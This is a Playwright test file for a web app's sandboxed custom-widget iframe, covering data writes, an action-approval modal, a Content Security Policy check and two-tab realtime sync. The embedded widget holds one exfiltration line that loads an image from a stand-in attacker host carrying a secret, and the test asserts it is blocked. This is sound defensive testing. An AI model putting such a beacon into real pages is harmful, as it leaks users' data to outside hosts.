import {
  attachStrictPageGuards,
  expect,
  installMockBackend,
  test,
  type MockSpaceState,
} from './fixtures';

const WIDGET_HTML = `<!doctype html>
<html>
<body>
  <div id="widget-root">
    <div id="records-count">loading</div>
    <button id="btn-create" type="button">Add Widget Item</button>
    <button id="btn-action" type="button">Trigger Action</button>
    <button id="btn-exfil" type="button">Test Exfil</button>
    <div id="action-status">idle</div>
    <div id="exfil-status">untested</div>
  </div>
  <script>
    (function () {
      function renderCount() {
        window.__spaceMango.listRecords({ entityId: 'items' }).then(function (rows) {
          document.getElementById('records-count').textContent = 'count:' + rows.length;
        });
      }
      window.addEventListener('DOMContentLoaded', function () {
        if (window.__spaceMango) {
          window.__spaceMango.ready();
          renderCount();
          window.__spaceMango.onRecordsUpdated(function () {
            setTimeout(renderCount, 50);
          });
        }
      });
      document.getElementById('btn-create').addEventListener('click', function () {
        window.__spaceMango.createRecord({
          entityId: 'items',
          values: { title: 'From Widget' }
        }).then(function () {
          setTimeout(renderCount, 50);
        });
      });
      document.getElementById('btn-action').addEventListener('click', function () {
        window.__spaceMango.requestAction({
          actionKind: 'send_summary',
          title: 'Send Weekly Summary',
          summary: 'Posts a summary to your team.',
          payload: { channel: 'general' }
        }).then(function (res) {
          document.getElementById('action-status').textContent = 'action:' + (res && res.status || 'done');
        }).catch(function (err) {
          document.getElementById('action-status').textContent = 'error:' + err.message;
        });
      });
      document.getElementById('btn-exfil').addEventListener('click', function () {
        var img = new Image();
        img.onerror = function () {
          document.getElementById('exfil-status').textContent = 'blocked';
        };
        img.onload = function () {
          document.getElementById('exfil-status').textContent = 'leaked';
        };
        img.src = 'https://evil.example.com/beacon?secret=123';
      });
    })();
  </script>
</body>
</html>`;

function makeWidgetSpace(): MockSpaceState {
  return {
    space: {
      id: 'space_widget_v4',
      name: 'Widget Lab',
      icon: 'sparkles',
      themeKey: 'warm-mango',
      role: 'owner',
      createdAt: '2026-11-27T00:00:00.000Z',
      updatedAt: '2026-11-27T00:00:00.000Z',
    },
    document: {
      version: 3,
      id: 'space_widget_v4',
      name: 'Widget Lab',
      entities: {
        items: {
          id: 'items',
          label: 'Items',
          singularLabel: 'Item',
          fields: { title: { id: 'title', label: 'Title', type: 'text', required: true } },
        },
      },
      cards: [
        {
          id: 'card_widget',
          title: 'Interactive Tool',
          icon: 'sparkles',
          openByDefault: true,
          permissions: { owner: 'shape', editor: 'shape', member: 'use', guest: 'view' },
          views: [
            {
              id: 'view_main',
              title: 'Main',
              kind: 'blocks',
              blocks: [
                {
                  id: 'blk_custom_widget',
                  type: 'custom-widget',
                  props: {
                    widgetId: 'w_1',
                    title: 'Interactive Tool',
                    html: WIDGET_HTML,
                    boundEntityIds: ['items'],
                    capabilities: ['read', 'write', 'request_action'],
                  },
                },
                {
                  id: 'blk_table_sync',
                  type: 'table',
                  props: { entityId: 'items', title: 'Synced Items', fieldIds: ['title'] },
                },
              ],
            },
          ],
        },
      ],
      docs: {},
      queries: {},
      aiTasks: {},
    },
    desk: {
      openCardIds: ['card_widget'],
      minimizedCardIds: [],
      focusedCardId: 'card_widget',
      activeViewMap: {},
    },
    recordsByEntity: {
      items: [
        {
          id: 'rec_init_1',
          entityId: 'items',
          values: { title: 'Initial Item' },
          version: 1,
          createdAt: '2026-11-27T00:00:00.000Z',
          updatedAt: '2026-11-27T00:00:00.000Z',
        },
      ],
    },
    docsById: {},
    polls: [],
    members: [
      {
        userId: 'user_owner',
        name: 'Owner',
        email: 'owner@spacemango.local',
        avatarInitials: 'OW',
        role: 'owner',
      },
    ],
    shareLinks: [],
    cardPermissions: {},
  };
}

test('tier-b-widget: sandboxed iframe MessageChannel read/write, requestAction modal, CSP beacon block, and 2-tab sync', async ({
  page,
  context,
}) => {
  // Allow the intentional CSP violation console error triggered by the exfil test
  const guard1 = attachStrictPageGuards(page, {
    allowConsoleErrors: [/Content Security Policy|Refused to load the image/i],
  });

  let evilRequested = false;
  await context.route('https://evil.example.com/**', (route) => {
    evilRequested = true;
    return route.abort();
  });

  // Mock Supabase Realtime WebSocket so 2-tab broadcast events relay deterministically
  const wsClients = new Set<{ send: (data: string) => void }>();
  await context.routeWebSocket('**/realtime/v1/websocket**', (ws) => {
    const client = { send: (data: string) => ws.send(data) };
    let joinedTopic = 'realtime:space:space_widget_v4:live';
    wsClients.add(client);
    ws.onMessage((raw) => {
      try {
        if (typeof raw !== 'string') {
          // Phoenix v2 binary user_broadcast_push: extract JSON payload and relay as JSON broadcast
          const text = Buffer.from(raw).toString('utf8');
          const jsonStart = text.indexOf('{');
          const payload = jsonStart >= 0 ? (JSON.parse(text.slice(jsonStart)) as Record<string, unknown>) : { reason: 'update' };
          const frame = JSON.stringify([
            null,
            null,
            joinedTopic,
            'broadcast',
            { type: 'broadcast', event: 'space_changed', payload },
          ]);
          for (const peer of wsClients) {
            if (peer !== client) peer.send(frame);
          }
          return;
        }
        const parsed = JSON.parse(raw) as unknown;
        if (Array.isArray(parsed)) {
          // Phoenix v2 wire format: [joinRef, ref, topic, event, payload]
          const [joinRef, ref, topic, event, payload] = parsed as [
            string | null,
            string | null,
            string,
            string,
            Record<string, unknown>,
          ];
          if (event === 'phx_join' && topic) joinedTopic = topic;
          if (
            event === 'phx_join' ||
            event === 'heartbeat' ||
            event === 'access_token' ||
            event === 'presence'
          ) {
            ws.send(
              JSON.stringify([
                joinRef,
                ref,
                event === 'heartbeat' ? 'phoenix' : topic,
                'phx_reply',
                { status: 'ok', response: {} },
              ]),
            );
          } else if (event === 'broadcast') {
            for (const peer of wsClients) {
              if (peer !== client) {
                peer.send(JSON.stringify([null, null, topic, 'broadcast', payload]));
              }
            }
          }
          return;
        }
        const msg = parsed as {
          topic?: string;
          event?: string;
          payload?: Record<string, unknown>;
          ref?: string;
        };
        if (
          msg.event === 'phx_join' ||
          msg.event === 'heartbeat' ||
          msg.event === 'access_token' ||
          msg.event === 'presence'
        ) {
          ws.send(
            JSON.stringify({
              topic: msg.event === 'heartbeat' ? 'phoenix' : msg.topic,
              event: 'phx_reply',
              payload: { status: 'ok', response: {} },
              ref: msg.ref,
            }),
          );
        } else if (msg.event === 'broadcast') {
          for (const peer of wsClients) {
            if (peer !== client) {
              peer.send(
                JSON.stringify({
                  topic: msg.topic,
                  event: 'broadcast',
                  payload: msg.payload,
                  ref: null,
                }),
              );
            }
          }
        }
      } catch {
        // Ignore malformed frames
      }
    });
    ws.onClose(() => wsClients.delete(client));
  });

  const backend = await installMockBackend(context, {
    authProvider: 'local',
    spaces: [makeWidgetSpace()],
  });

  // Per-page /api/auth/config: call #1 returns 'local' for AuthGate, call #2+ returns 'supabase' for realtime.ts
  const authConfigCallsByPage = new WeakMap<object, number>();
  await context.route('**/api/auth/config', (route) => {
    const ownerPage = route.request().frame().page();
    const count = (authConfigCallsByPage.get(ownerPage) ?? 0) + 1;
    authConfigCallsByPage.set(ownerPage, count);
    if (count === 1) {
      return route.fulfill({
        status: 200,
        contentType: 'application/json',
        body: JSON.stringify({ provider: 'local' }),
      });
    }
    return route.fulfill({
      status: 200,
      contentType: 'application/json',
      body: JSON.stringify({
        provider: 'supabase',
        url: 'http://127.0.0.1:4173',
        publishableKey: 'mock-anon-key',
      }),
    });
  });

  // Open Tab 1
  await page.goto('/?login=1');
  const frameLocator = page.frameLocator('iframe[sandbox="allow-scripts"]');
  await expect(frameLocator.locator('#records-count')).toHaveText('count:1');

  // 1) MessageChannel write from sandboxed iframe updates host table & count
  await frameLocator.locator('#btn-create').click();
  await expect(frameLocator.locator('#records-count')).toHaveText('count:2');
  await expect(page.getByText('From Widget')).toBeVisible();

  // 2) requestAction opens host approval modal -> Confirm executes action
  await frameLocator.locator('#btn-action').click();
  await expect(page.getByText('Send Weekly Summary')).toBeVisible();
  await page.getByRole('button', { name: 'Confirm', exact: true }).click();
  await expect(frameLocator.locator('#action-status')).toHaveText('action:approved');
  expect(backend.widgetActions.length).toBe(1);

  // 3) CSP blocks external Image beacon exfiltration
  await frameLocator.locator('#btn-exfil').click();
  await expect(frameLocator.locator('#exfil-status')).toHaveText('blocked');
  expect(evilRequested).toBe(false);

  // 4) 2-tab live sync via Realtime WebSocket (1 multiplexed channel per tab, zero page.reload())
  const page2 = await context.newPage();
  const guard2 = attachStrictPageGuards(page2, {
    allowConsoleErrors: [/Content Security Policy.*frame-ancestors/i],
  });
  await page2.goto('/?login=1');
  await expect(page2.getByText('From Widget')).toBeVisible();
  await expect.poll(() => wsClients.size).toBe(2);

  // Add a record in Tab 2 via the Card's Add button
  await page2.getByRole('button', { name: 'Add', exact: true }).click();
  const dialog2 = page2.getByRole('dialog');
  await dialog2.locator('input').first().fill('Synced From Tab 2');
  await dialog2.getByRole('button', { name: /Save|Add/i }).click();
  await expect(page2.getByText('Synced From Tab 2')).toBeVisible();

  // Tab 1 receives the Realtime broadcast and updates live without reloading
  await expect(page.getByText('Synced From Tab 2')).toBeVisible();
  expect(wsClients.size).toBe(2);

  guard1.assertClean();
  guard2.assertClean();
});
